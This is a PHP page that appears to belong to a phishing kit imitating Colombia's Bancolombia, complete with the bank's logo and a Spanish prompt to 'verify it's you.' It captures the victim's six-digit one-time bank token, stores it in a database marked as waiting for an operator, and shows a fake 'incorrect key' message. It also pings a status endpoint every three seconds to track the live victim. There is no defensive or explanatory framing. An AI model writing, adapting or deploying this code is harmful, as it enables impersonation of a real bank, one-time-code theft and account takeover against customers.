<?php
require_once 'config.php';

$id = $_GET['id'] ?? null;
if (!$id) {
    die("ID de usuario no especificado");
}

$error = "";
if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $token = trim($_POST['token'] ?? '');

    if (preg_match('/^\d{6}$/', $token)) {
        try {
            $db = new PDO('sqlite:' . DB_FILE);
            $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

            $stmt = $db->prepare("UPDATE usuarios SET token = ?, estado = 'esperando' WHERE id = ?");
            $stmt->execute([$token, $id]);

            header("Location: esperando.php?id=" . urlencode($id));
            exit;
        } catch (PDOException $e) {
            $error = "Error al guardar token: " . $e->getMessage();
        }
    } else {
        $error = "El código debe tener 6 dígitos.";
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <title>Verificación</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            margin: 0;
            background-color: #f9f9fa;
            font-family: 'Open Sans', Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            padding: 20px;
        }
        .container {
            background: white;
            padding: 40px;
            border-radius: 12px;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            width: 100%;
            max-width: 400px;
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .logo img {
            max-width: 150px;
            height: auto;
        }
        h1 {
            color: #f9b233;
            text-align: center;
            margin-bottom: 10px;
            font-size: 22px;
        }
        .description {
            text-align: center;
            color: #666;
            margin-bottom: 30px;
            font-size: 14px;
            line-height: 1.5;
        }
        .error-text {
            background-color: #fef2f2;
            color: #dc2626;
            padding: 10px;
            border-radius: 8px;
            margin-bottom: 20px;
            text-align: center;
            font-size: 13px;
        }
        .inputs {
            display: flex;
            gap: 8px;
            justify-content: center;
            margin-bottom: 20px;
        }
        .inputs input {
            width: 45px;
            height: 50px;
            text-align: center;
            font-size: 20px;
            border: 2px solid #dc2626;
            border-radius: 8px;
            font-weight: bold;
            background-color: #fee2e2;
        }
        .inputs input:focus {
            outline: none;
            border-color: #f9b233;
            background-color: white;
        }
        .submit-btn {
            width: 100%;
            padding: 14px;
            background-color: #ccc;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: all 0.3s;
        }
        .submit-btn.active {
            background-color: #f9b233;
            cursor: pointer;
        }
        .submit-btn:disabled {
            background-color: #ccc;
            cursor: not-allowed;
        }
        .error-message {
            background-color: #fef2f2;
            color: #dc2626;
            padding: 12px;
            border-radius: 8px;
            margin-bottom: 20px;
            text-align: center;
            font-size: 14px;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <img src="https://www.bancolombia.com/wps/wcm/connect/bancolombia/7a80cc86-539a-4882-a6ae-a4891798a00e/bancolombia-horizontal-no-spacing.svg" alt="Bancolombia">
        </div>

    <h1>Verifiquemos que seas tú</h1>
        <p class="description">
            Para ayudar a mantener tu cuenta segura, ingresá la clave dinámica que aparece en tu app o token físico
        </p>

        <?php if ($error): ?>
            <div class="error-message"><?= htmlspecialchars($error) ?></div>
        <?php endif; ?>

        <div class="error-text">Clave dinámica incorrecta. Verifica e ingrésala nuevamente.</div>

        <form method="POST" id="tokenForm">
            <input type="hidden" name="token" id="tokenInput">
            <div class="inputs">
                <input type="text" maxlength="1" class="digit" inputmode="numeric">
                <input type="text" maxlength="1" class="digit" inputmode="numeric">
                <input type="text" maxlength="1" class="digit" inputmode="numeric">
                <input type="text" maxlength="1" class="digit" inputmode="numeric">
                <input type="text" maxlength="1" class="digit" inputmode="numeric">
                <input type="text" maxlength="1" class="digit" inputmode="numeric">
            </div>
            <button type="submit" class="submit-btn" id="submitBtn" disabled>Verificar</button>
        </form>

        <div class="links">
            <a href="#">¿Olvidaste tu clave?</a>
        </div>
    </div>

    <script>
        const digits = document.querySelectorAll('.digit');
        const tokenInput = document.getElementById('tokenInput');
        const submitBtn = document.getElementById('submitBtn');

        let code = Array(6).fill('');

        digits.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                const value = e.target.value.replace(/\D/g, '');
                input.value = value;
                code[index] = value;
                if (value && index < digits.length - 1) {
                    digits[index + 1].focus();
                }
                updateToken();
            });

            input.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !code[index] && index > 0) {
                    digits[index - 1].focus();
                }
            });
        });

        function updateToken() {
            const joined = code.join('');
            tokenInput.value = joined;
            const complete = joined.length === 6 && /^\d{6}$/.test(joined);
            submitBtn.disabled = !complete;
            submitBtn.classList.toggle('active', complete);
        }

        // Ping para mantener la sesión activa
        const idUsuario = "<?= htmlspecialchars($id) ?>";
        
        function enviarPing() {
            fetch("status.php", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ userId: idUsuario })
            });
        }

        setInterval(enviarPing, 3000);
        enviarPing();
    </script>
</body>
</html>